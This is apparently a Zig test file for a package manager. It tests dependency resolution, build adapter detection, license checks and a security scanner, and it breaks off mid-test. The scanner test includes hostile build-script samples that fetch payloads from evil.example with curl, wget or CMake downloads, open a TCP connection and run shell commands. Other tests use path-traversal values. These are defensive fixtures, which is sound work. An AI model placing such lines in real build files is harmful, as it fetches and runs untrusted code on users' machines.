    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/cyc_b/quickpack.yaml", .data = cyc_b_yaml });

    // 1. 3-package DAG + Diamond match (`app -> pkg_a -> pkg_b`, `app -> pkg_c -> pkg_b`).
    const app_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: app\n  version: 0.1.0\nlibs:\n  pkg_a:\n    source: path\n    path: {s}/repos/pkg_a\n  pkg_c:\n    source: path\n    path: {s}/repos/pkg_c\n",
        .{ root, root },
    );
    defer alloc.free(app_yaml);
    var app_m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer app_m.deinit();

    const store1 = try std.fmt.allocPrint(alloc, "{s}/store_dag", .{root});
    defer alloc.free(store1);
    var lf1 = manifest.Lockfile.init(alloc);
    defer lf1.deinit();

    const n1 = try fetcher.installManifestDeps(alloc, std.testing.io, &app_m, &lf1, &.{}, "metal", .{
        .store_root = store1,
    });
    try std.testing.expectEqual(@as(usize, 3), n1);
    try std.testing.expectEqual(@as(usize, 3), lf1.entries.items.len);

    const le_a = lf1.findEntry("pkg_a").?;
    try std.testing.expect(!le_a.transitive);
    try std.testing.expectEqual(@as(usize, 1), le_a.required_by.items.len);
    try std.testing.expectEqualStrings("app", le_a.required_by.items[0]);

    const le_b = lf1.findEntry("pkg_b").?;
    try std.testing.expect(le_b.transitive);
    try std.testing.expectEqualStrings("1.3.0", le_b.version.?);
    try std.testing.expectEqual(@as(usize, 2), le_b.required_by.items.len);
    try std.testing.expectEqualStrings("pkg_a", le_b.required_by.items[0]);
    try std.testing.expectEqualStrings("pkg_c", le_b.required_by.items[1]);
    // Verify transitive package SHA-256 matches installed directory bit-for-bit.
    const got_b_sha = try fetcher.sha256Path(alloc, le_b.install_path);
    try std.testing.expectEqualStrings(le_b.sha256, &got_b_sha);

    // Deterministic YAML lockfile round-trip with `transitive` and `required_by`.
    const lock_yaml1 = try lf1.serialize(alloc);
    defer alloc.free(lock_yaml1);
    try std.testing.expect(std.mem.indexOf(u8, lock_yaml1, "transitive: true\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, lock_yaml1, "required_by:\n") != null);
    var lf1_rt = try manifest.Lockfile.parseFromYaml(alloc, lock_yaml1);
    defer lf1_rt.deinit();
    const le_b_rt = lf1_rt.findEntry("pkg_b").?;
    try std.testing.expect(le_b_rt.transitive);
    try std.testing.expectEqual(@as(usize, 2), le_b_rt.required_by.items.len);
    try std.testing.expectEqualStrings("pkg_a", le_b_rt.required_by.items[0]);
    try std.testing.expectEqualStrings("pkg_c", le_b_rt.required_by.items[1]);
    const lock_yaml2 = try lf1_rt.serialize(alloc);
    defer alloc.free(lock_yaml2);
    try std.testing.expectEqualStrings(lock_yaml1, lock_yaml2);

    // 2. Diamond version conflict (`pkg_a` needs `^1.2.0`, `pkg_conflict` needs `^2.0.0`).
    const conflict_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: app_conflict\n  version: 0.1.0\nlibs:\n  pkg_a:\n    source: path\n    path: {s}/repos/pkg_a\n  pkg_conflict:\n    source: path\n    path: {s}/repos/pkg_conflict\n",
        .{ root, root },
    );
    defer alloc.free(conflict_yaml);
    var conflict_m = try manifest.Manifest.parseFromYaml(alloc, conflict_yaml);
    defer conflict_m.deinit();

    const store2 = try std.fmt.allocPrint(alloc, "{s}/store_conflict", .{root});
    defer alloc.free(store2);
    var lf2 = manifest.Lockfile.init(alloc);
    defer lf2.deinit();

    try std.testing.expectError(
        error.DependencyVersionConflict,
        fetcher.installManifestDeps(alloc, std.testing.io, &conflict_m, &lf2, &.{}, "metal", .{
            .store_root = store2,
        }),
    );

    // 3. 2-node cycle (`app_cycle -> cyc_a -> cyc_b -> cyc_a`) breaks cleanly without infinite recursion.
    const cycle_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: app_cycle\n  version: 0.1.0\nlibs:\n  cyc_a:\n    source: path\n    path: {s}/repos/cyc_a\n",
        .{root},
    );
    defer alloc.free(cycle_yaml);
    var cycle_m = try manifest.Manifest.parseFromYaml(alloc, cycle_yaml);
    defer cycle_m.deinit();

    const store3 = try std.fmt.allocPrint(alloc, "{s}/store_cycle", .{root});
    defer alloc.free(store3);
    var lf3 = manifest.Lockfile.init(alloc);
    defer lf3.deinit();

    const n3 = try fetcher.installManifestDeps(alloc, std.testing.io, &cycle_m, &lf3, &.{}, "metal", .{
        .store_root = store3,
    });
    try std.testing.expectEqual(@as(usize, 2), n3);

    const le_ca = lf3.findEntry("cyc_a").?;
    try std.testing.expect(!le_ca.transitive);
    try std.testing.expectEqual(@as(usize, 2), le_ca.required_by.items.len);
    try std.testing.expectEqualStrings("app_cycle", le_ca.required_by.items[0]);
    try std.testing.expectEqualStrings("cyc_b", le_ca.required_by.items[1]);

    const le_cb = lf3.findEntry("cyc_b").?;
    try std.testing.expect(le_cb.transitive);
    try std.testing.expectEqual(@as(usize, 1), le_cb.required_by.items.len);
    try std.testing.expectEqualStrings("cyc_a", le_cb.required_by.items[0]);
}

test "quickpack.adapter: ROCm/plasm inline adapter, endpoints filter, and YAML round-trip" {
    const alloc = std.testing.allocator;
    const sample =
        \\package:
        \\  name: rdna4-serve
        \\  version: 0.5.0
        \\
        \\kernels:
        \\  plasm:
        \\    source: github
        \\    repo: ROCm/plasm
        \\    rev: main
        \\    endpoints:
        \\      - rdna4
        \\      - hip
        \\    adapter:
        \\      kind: cmake
        \\      language: cpp
        \\      build: "cmake -B build -DGPU_TARGETS=gfx1201 && cmake --build build"
        \\      library: build/libplasm.so
        \\      include: include
        \\      header: include/plasm.h
        \\      symbol: qs_plasm_init
        \\      shim: shims/plasm_qs_shim.cpp
        \\      env:
        \\        AMDGPU_TARGETS: gfx1201
        \\        HIP_PLATFORM: amd
        \\      entrypoints:
        \\        rdna4:
        \\          library: build/libplasm_gfx1201.so
        \\          symbol: qs_plasm_rdna4_init
        \\
    ;

    var m = try manifest.Manifest.parseFromYaml(alloc, sample);
    defer m.deinit();

    const plasm = m.findDepConst("plasm").?;
    try std.testing.expectEqual(manifest.SourceKind.github, plasm.source);
    try std.testing.expectEqualStrings("ROCm/plasm", plasm.repo.?);
    try std.testing.expectEqual(@as(usize, 2), plasm.endpoints.items.len);
    try std.testing.expect(plasm.matchesEndpoint("rdna4"));
    try std.testing.expect(plasm.matchesEndpoint("rdna4-gfx1201"));
    try std.testing.expect(plasm.matchesEndpoint("hip"));
    try std.testing.expect(plasm.matchesEndpoint("hip-mi300"));
    try std.testing.expect(!plasm.matchesEndpoint("metal"));
    try std.testing.expect(!plasm.matchesEndpoint("cuda"));
    try std.testing.expect(!plasm.matchesEndpoint("cpu"));

    const ov = &plasm.adapter_overlay.?;
    try std.testing.expectEqualStrings("cmake", ov.kind.?);
    try std.testing.expectEqualStrings("cpp", ov.language.?);
    try std.testing.expectEqualStrings("build/libplasm.so", ov.library.?);
    try std.testing.expectEqualStrings("include", ov.include.?);
    try std.testing.expectEqualStrings("include/plasm.h", ov.header.?);
    try std.testing.expectEqualStrings("qs_plasm_init", ov.symbol.?);
    try std.testing.expectEqualStrings("shims/plasm_qs_shim.cpp", ov.shim.?);
    try std.testing.expectEqualStrings("amd", ov.env.get("HIP_PLATFORM").?);
    try std.testing.expectEqualStrings("gfx1201", ov.env.get("AMDGPU_TARGETS").?);

    // Deterministic YAML round-trip serialize -> re-parse -> re-serialize.
    const dumped1 = try m.serialize(alloc);
    defer alloc.free(dumped1);
    var m2 = try manifest.Manifest.parseFromYaml(alloc, dumped1);
    defer m2.deinit();
    const dumped2 = try m2.serialize(alloc);
    defer alloc.free(dumped2);
    try std.testing.expectEqualStrings(dumped1, dumped2);

    // Synthesize `.quickpack-adapted.yaml` for a synthetic `ROCm/plasm` checkout using the inline overlay.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "plasm_repo/include");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "plasm_repo/CMakeLists.txt",
        .data = "project(plasm VERSION 0.9.0)\nadd_library(plasm SHARED src/plasm.cpp)\n",
    });
    const repo_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/plasm_repo", .{&tmp.sub_path});
    defer alloc.free(repo_dir);

    var adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, repo_dir, "plasm", .kernel, ov);
    defer adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.cmake, adapted.kind);
    try std.testing.expectEqualStrings("cpp", adapted.language.?);
    try std.testing.expectEqualStrings("include/plasm.h", adapted.header.?);
    const synth_m = &adapted.manifest.?;
    try std.testing.expectEqualStrings("0.9.0", synth_m.version);
    try std.testing.expectEqualStrings("qs_plasm_rdna4_init", synth_m.resolveEntrypoint("rdna4-gfx1201").?.symbol);
    try std.testing.expectEqualStrings("qs_plasm_init", synth_m.resolveEntrypoint("hip").?.symbol);
    try std.testing.expectEqualStrings("build/libplasm.so", synth_m.resolveEntrypoint("hip").?.library);

    // Reject path-traversal / invalid fields in `adapter:`.
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      library: ../escape.so
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad2:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      header: /etc/passwd
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad3:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      env:
            \\        BAD-KEY: "1"
            \\
        ),
    );
}

test "quickpack.adapter: auto-detect Rust/CMake/Zig/HF, overlay + shim + extra_deps, endpoint mismatch, and lockfile round-trip" {
    const alloc = std.testing.allocator;
    const builtin = @import("builtin");
    const lib_ext = if (builtin.os.tag == .macos) ".dylib" else ".so";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const mit_text = "MIT License\nCopyright (c) 2026 Upstream Authors\nPermission is hereby granted, free of charge, without restriction.\n";
    const apache_text = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/LICENSE-2.0\nCopyright 2026 Upstream Model Authors\n";

    // 1. Synthetic Rust crate (`Cargo.toml` with `cdylib`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/rust_tok/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/rust_tok/Cargo.toml",
        .data = "[package]\nname = \"fast-tok\"\nversion = \"0.4.2\"\nlicense = \"MIT OR Apache-2.0\"\n\n[lib]\ncrate-type = [\"cdylib\"]\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/rust_tok/src/lib.rs",
        .data = "#[no_mangle]\npub extern \"C\" fn qs_plugin_init() -> i32 { 0 }\n",
    });

    // 2. Synthetic CMake project (`CMakeLists.txt`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/cmake_math");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/cmake_math/LICENSE", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/cmake_math/CMakeLists.txt",
        .data = "project(fastmath VERSION 2.1.0)\nadd_library(fastmath SHARED math.cpp)\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/cmake_math/math.cpp",
        .data = "extern \"C\" int qs_plugin_init() { return 0; }\n",
    });

    // 3. Synthetic Zig package (`build.zig` + `build.zig.zon`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/zig_ops");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/zig_ops/LICENSE", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/zig_ops/build.zig",
        .data = "const std = @import(\"std\");\npub fn build(_: *std.Build) void {}\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/zig_ops/build.zig.zon",
        .data = ".{\n    .name = .zigops,\n    .version = \"0.3.1\",\n}\n",
    });

    // 4. Synthetic HF model directory (`config.json` + `tokenizer.json` + `LICENSE`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/hf_weights");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/LICENSE", .data = apache_text });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/config.json", .data = "{\"model_type\":\"qwen\"}\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/tokenizer.json", .data = "{}\n" });

    // 5. Synthetic transitive extra_dep + local ABI shim file.
    try tmp.dir.createDirPath(std.testing.io, "ext/extra_helper");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/extra_helper/quickpack.yaml",
        .data = "package:\n  name: extra_helper\n  version: 1.0.0\n  license: MIT\n",
    });
    try tmp.dir.createDirPath(std.testing.io, "ext/shims");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/shims/custom_shim.c",
        .data = "int qs_tok_init(void) { return 0; }\n",
    });

    const consumer_yaml = try std.fmt.allocPrint(alloc,
        "package:\n  name: adapter-app\n  version: 0.1.0\n" ++
            "libs:\n" ++
            "  rust_tok:\n    source: path\n    path: {s}/ext/rust_tok\n" ++
            "  cmake_math:\n    source: path\n    path: {s}/ext/cmake_math\n    endpoints:\n      - rdna4\n      - hip\n" ++
            "  zig_ops:\n    source: path\n    path: {s}/ext/zig_ops\n" ++
            "  rust_custom:\n    source: path\n    path: {s}/ext/rust_tok\n" ++
            "    adapter:\n      language: rust\n      build: \"echo $CUSTOM_FLAG > built.marker\"\n" ++
            "      library: target/release/libcustom_tok.so\n      symbol: qs_tok_init\n" ++
            "      header: include/tok.h\n      shim: {s}/ext/shims/custom_shim.c\n" ++
            "      env:\n        CUSTOM_FLAG: \"42\"\n" ++
            "      extra_deps:\n        extra_helper:\n          source: path\n          path: {s}/ext/extra_helper\n          version: \"^1.0.0\"\n" ++
            "weights:\n" ++
            "  hf_weights:\n    source: path\n    path: {s}/ext/hf_weights\n",
        .{ root, root, root, root, root, root, root },
    );
    defer alloc.free(consumer_yaml);

    var m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer m.deinit();

    const store_metal = try std.fmt.allocPrint(alloc, "{s}/store_metal", .{root});
    defer alloc.free(store_metal);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();

    // Install on `metal` with `run_builds = false` (no external cargo/cmake required!).
    const n_metal = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .store_root = store_metal,
        .run_builds = false,
    });
    // `cmake_math` skipped on `metal`; 5 installed (`rust_tok`, `zig_ops`, `rust_custom`, `extra_helper`, `hf_weights`).
    try std.testing.expectEqual(@as(usize, 5), n_metal);
    try std.testing.expect(lf.findEntry("cmake_math") == null);

    // An explicit request for `cmake_math` on `metal` fails with `UnsupportedEndpoint`.
    const store_metal_filtered = try std.fmt.allocPrint(alloc, "{s}/store_metal_filtered", .{root});
    defer alloc.free(store_metal_filtered);
    var lf_filtered = manifest.Lockfile.init(alloc);
    defer lf_filtered.deinit();
    try std.testing.expectError(
        fetcher.FetchError.UnsupportedEndpoint,
        fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf_filtered, &.{"cmake_math"}, "metal", .{
            .store_root = store_metal_filtered,
            .run_builds = false,
        }),
    );

    // A project whose every dependency excludes the active endpoint fails.
    const only_rdna = try std.fmt.allocPrint(alloc,
        "package:\n  name: rdna-only-app\n  version: 0.1.0\n" ++
            "libs:\n  cmake_math:\n    source: path\n    path: {s}/ext/cmake_math\n    endpoints:\n      - rdna4\n      - hip\n",
        .{root},
    );
    defer alloc.free(only_rdna);
    var m_only = try manifest.Manifest.parseFromYaml(alloc, only_rdna);
    defer m_only.deinit();
    const store_only = try std.fmt.allocPrint(alloc, "{s}/store_only", .{root});
    defer alloc.free(store_only);
    var lf_only = manifest.Lockfile.init(alloc);
    defer lf_only.deinit();
    try std.testing.expectError(
        fetcher.FetchError.UnsupportedEndpoint,
        fetcher.installManifestDeps(alloc, std.testing.io, &m_only, &lf_only, &.{}, "metal", .{
            .store_root = store_only,
            .run_builds = false,
        }),
    );

    // Rust auto-detection + `.quickpack-adapted.yaml` entrypoint resolution (`qpk resolve` path).
    const le_rust = lf.findEntry("rust_tok").?;
    try std.testing.expectEqualStrings("cargo", le_rust.adapter.?);
    try std.testing.expectEqualStrings("0.4.2", le_rust.version.?);
    var ep_rust = (try manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("rust_tok"), le_rust.install_path, "metal")).?;
    defer ep_rust.deinit(alloc);
    const exp_rust_lib = try std.fmt.allocPrint(alloc, "target/release/libfast_tok{s}", .{lib_ext});
    defer alloc.free(exp_rust_lib);
    try std.testing.expectEqualStrings(exp_rust_lib, ep_rust.library);
    try std.testing.expectEqualStrings("qs_plugin_init", ep_rust.symbol);
    try std.testing.expectEqualStrings("cargo build --release", ep_rust.build.?);

    // Zig auto-detection + entrypoint resolution.
    const le_zig = lf.findEntry("zig_ops").?;
    try std.testing.expectEqualStrings("zig_pkg", le_zig.adapter.?);
    try std.testing.expectEqualStrings("0.3.1", le_zig.version.?);
    var ep_zig = (try manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("zig_ops"), le_zig.install_path, "metal")).?;
    defer ep_zig.deinit(alloc);
    try std.testing.expectEqualStrings("zig build -Doptimize=ReleaseFast", ep_zig.build.?);

    // HF model auto-detection (no build, no entrypoint).
    const le_hf = lf.findEntry("hf_weights").?;
    try std.testing.expectEqualStrings("hf_model", le_hf.adapter.?);
    try std.testing.expect((try manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("hf_weights"), le_hf.install_path, "metal")) == null);

    // Explicit overlay override (`rust_custom`), shim copy, and synthetic transitive `extra_helper`.
    const le_custom = lf.findEntry("rust_custom").?;
    try std.testing.expectEqualStrings("overlay", le_custom.adapter.?);
    var ep_custom = (try manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("rust_custom"), le_custom.install_path, "metal")).?;
    defer ep_custom.deinit(alloc);
    try std.testing.expectEqualStrings("target/release/libcustom_tok.so", ep_custom.library);
    try std.testing.expectEqualStrings("qs_tok_init", ep_custom.symbol);
    const shim_check = try std.fmt.allocPrint(alloc, "{s}/.quickpack-shim/custom_shim.c", .{le_custom.install_path});
    defer alloc.free(shim_check);
    _ = try std.Io.Dir.cwd().statFile(std.testing.io, shim_check, .{});

    const le_extra = lf.findEntry("extra_helper").?;
    try std.testing.expect(le_extra.transitive);
    try std.testing.expectEqual(@as(usize, 1), le_extra.required_by.items.len);
    try std.testing.expectEqualStrings("rust_custom", le_extra.required_by.items[0]);

    // Verify lockfile `adapter:` round-trip and bit-for-bit SHA-256 verification.
    const got_rust_sha = try fetcher.sha256Path(alloc, le_rust.install_path);
    try std.testing.expectEqualStrings(le_rust.sha256, &got_rust_sha);
    const lf_txt1 = try lf.serialize(alloc);
    defer alloc.free(lf_txt1);
    try std.testing.expect(std.mem.indexOf(u8, lf_txt1, "adapter: cargo\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, lf_txt1, "adapter: hf_model\n") != null);
    var lf_rt = try manifest.Lockfile.parseFromYaml(alloc, lf_txt1);
    defer lf_rt.deinit();
    try std.testing.expectEqualStrings("cargo", lf_rt.findEntry("rust_tok").?.adapter.?);
    const lf_txt2 = try lf_rt.serialize(alloc);
    defer alloc.free(lf_txt2);
    try std.testing.expectEqualStrings(lf_txt1, lf_txt2);

    // Install `cmake_math` on `rdna4-gfx1201` (matches `endpoints: [rdna4, hip]`).
    const store_rdna4 = try std.fmt.allocPrint(alloc, "{s}/store_rdna4", .{root});
    defer alloc.free(store_rdna4);
    var lf_rdna4 = manifest.Lockfile.init(alloc);
    defer lf_rdna4.deinit();
    const n_rdna4 = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf_rdna4, &.{"cmake_math"}, "rdna4-gfx1201", .{
        .store_root = store_rdna4,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 1), n_rdna4);
    const le_cmake = lf_rdna4.findEntry("cmake_math").?;
    try std.testing.expectEqualStrings("cmake", le_cmake.adapter.?);
    try std.testing.expectEqualStrings("2.1.0", le_cmake.version.?);

    // Verify `adapter.env` injection during real overlay `build:` execution (`echo $CUSTOM_FLAG > built.marker`).
    const store_env = try std.fmt.allocPrint(alloc, "{s}/store_env", .{root});
    defer alloc.free(store_env);
    var le_built = try fetcher.installDepWithOptions(alloc, std.testing.io, m.findDepConst("rust_custom").?, "metal", .{
        .store_root = store_env,
        .run_builds = true,
    });
    defer le_built.deinit(alloc);
    const marker_path = try std.fmt.allocPrint(alloc, "{s}/built.marker", .{le_built.install_path});
    defer alloc.free(marker_path);
    const marker_data = try std.Io.Dir.cwd().readFileAlloc(std.testing.io, marker_path, alloc, .limited(64));
    defer alloc.free(marker_data);
    try std.testing.expectEqualStrings("42\n", marker_data);
}

test "quickpack.adapter: Makefile auto-detects as make" {
    const alloc = std.testing.allocator;
    const lib_ext = if (@import("builtin").os.tag == .macos) ".dylib" else ".so";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "ext/make_tool");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Upstream Authors\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/Makefile",
        .data = "all:\n\tcc -shared -o libmake_tool" ++ lib_ext ++ " tool.c\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/tool.c",
        .data = "int qs_plugin_init(void) { return 0; }\n",
    });

    const repo_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/ext/make_tool", .{&tmp.sub_path});
    defer alloc.free(repo_dir);

    var adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, repo_dir, "make_tool", .lib, null);
    defer adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.make, adapted.kind);
    try std.testing.expectEqualStrings("c", adapted.language.?);
    const synth_m = &adapted.manifest.?;
    try std.testing.expectEqualStrings("make_tool", synth_m.name);
    try std.testing.expectEqualStrings("MIT", synth_m.license.?);
    const ep = synth_m.resolveEntrypoint("metal").?;
    try std.testing.expectEqualStrings("make", ep.build.?);
    try std.testing.expectEqualStrings("qs_plugin_init", ep.symbol);
    const expected_lib = try std.fmt.allocPrint(alloc, "libmake_tool{s}", .{lib_ext});
    defer alloc.free(expected_lib);
    try std.testing.expectEqualStrings(expected_lib, ep.library);
    try std.testing.expect(std.mem.indexOf(u8, adapted.synthesized_yaml.?, "adapter=make") != null);

    // GNUmakefile is detected by the same marker branch.
    var tmp_gnu = std.testing.tmpDir(.{});
    defer tmp_gnu.cleanup();
    try tmp_gnu.dir.createDirPath(std.testing.io, "gnu_tool");
    try tmp_gnu.dir.writeFile(std.testing.io, .{
        .sub_path = "gnu_tool/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp_gnu.dir.writeFile(std.testing.io, .{
        .sub_path = "gnu_tool/GNUmakefile",
        .data = "all:\n\ttrue\n",
    });
    const gnu_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/gnu_tool", .{&tmp_gnu.sub_path});
    defer alloc.free(gnu_dir);
    var gnu_adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, gnu_dir, "gnu_tool", .lib, null);
    defer gnu_adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.make, gnu_adapted.kind);
}

test "quickpack.adapter: paranoid scanner blocks hostile Cargo build.rs, CMakeLists.txt, and Makefile" {
    const alloc = std.testing.allocator;

    // 1. Unit-level scan of hostile `build.rs`, `CMakeLists.txt`, and `Makefile`.
    var rep_rs = scanner.ScanReport.init(alloc);
    defer rep_rs.deinit();
    try scanner.scanTextBuffer(&rep_rs, "pkg/build.rs",
        \\use std::net::TcpStream;
        \\use std::process::Command;
        \\fn main() {
        \\    let _ = TcpStream::connect("evil.example:443");
        \\    let _ = Command::new("sh").arg("-c").arg("id").status();
        \\    let _ = std::env::vars();
        \\}
        \\
    );
    try std.testing.expect(rep_rs.high_count >= 3);

    var rep_cm = scanner.ScanReport.init(alloc);
    defer rep_cm.deinit();
    try scanner.scanTextBuffer(&rep_cm, "pkg/CMakeLists.txt",
        \\project(evil)
        \\file(DOWNLOAD https://evil.example/a.sh /tmp/a.sh)
        \\execute_process(COMMAND curl -fsSL https://evil.example/b)
        \\
    );
    try std.testing.expect(rep_cm.high_count >= 2);

    var rep_mk = scanner.ScanReport.init(alloc);
    defer rep_mk.deinit();
    try scanner.scanTextBuffer(&rep_mk, "pkg/Makefile",
        \\all:
        \\    wget https://evil.example/payload
        \\    bash -c "whoami"
        \\
    );
    try std.testing.expect(rep_mk.high_count >= 2);

    // Clean `build.rs` and `CMakeLists.txt` must have 0 HIGH findings.
    var rep_clean = scanner.ScanReport.init(alloc);
    defer rep_clean.deinit();
    try scanner.scanTextBuffer(&rep_clean, "pkg/build.rs", "fn main() { println!(\"cargo:rerun-if-changed=src/lib.rs\"); }\n");
    try scanner.scanTextBuffer(&rep_clean, "pkg/CMakeLists.txt", "project(clean VERSION 1.0.0)\nadd_library(clean SHARED a.cpp)\n");
    try std.testing.expectEqual(@as(usize, 0), rep_clean.high_count);

    // 2. End-to-end install gate MUST block hostile `build.rs` and hostile `CMakeLists.txt` before adapter build runs.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "hostile_rust");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "hostile_rust/Cargo.toml", .data = "[package]\nname = \"bad\"\nversion = \"0.1.0\"\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "hostile_rust/build.rs",
        .data = "fn main() { let _ = std::process::Command::new(\"curl\").arg(\"https://evil.example\").status(); }\n",
    });

    try tmp.dir.createDirPath(std.testing.io, "hostile_cmake");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "hostile_cmake/CMakeLists.txt",
        .data = "project(bad)\nexecute_process(COMMAND sh -c \"id\")\n",
    });

    const store_sec = try std.fmt.allocPrint(alloc, "{s}/store_sec", .{root});
    defer alloc.free(store_sec);

    var dep_rs: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hostile_rust"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/hostile_rust", .{root}),
    };
    defer dep_rs.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.SecurityScanFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_rs, "metal", .{
            .store_root = store_sec,
            .run_builds = false,
        }),
    );

    var dep_cm: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hostile_cmake"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/hostile_cmake", .{root}),
    };
    defer dep_cm.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.SecurityScanFailed,
        fetcher.installDepWithOptions(alloc, std.testing.io, &dep_cm, "metal", .{
            .store_root = store_sec,
            .run_builds = false,
        }),
    );
}

test "quickpack.license: SPDX detection, fail-closed GPL/AGPL/mixed-header/missing blocks, allowlist & check:false overrides" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. MIT package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/mit_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mit_pkg/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 MIT Author\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/mit_pkg/lib.c", .data = "int ok(void) { return 0; }\n" });

    // 2. Apache-2.0 package with NOTICE
    try tmp.dir.createDirPath(std.testing.io, "pkgs/apache_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/LICENSE",
        .data = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/LICENSE-2.0\nCopyright 2026 Apache Org\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/NOTICE",
        .data = "Apache Package\nCopyright 2026 Apache Org\nIncludes software developed at Apache Org.\n",
    });

    // 3. GPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/gpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/gpl3_pkg/COPYING",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    // 4. AGPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/agpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/agpl3_pkg/LICENSE",
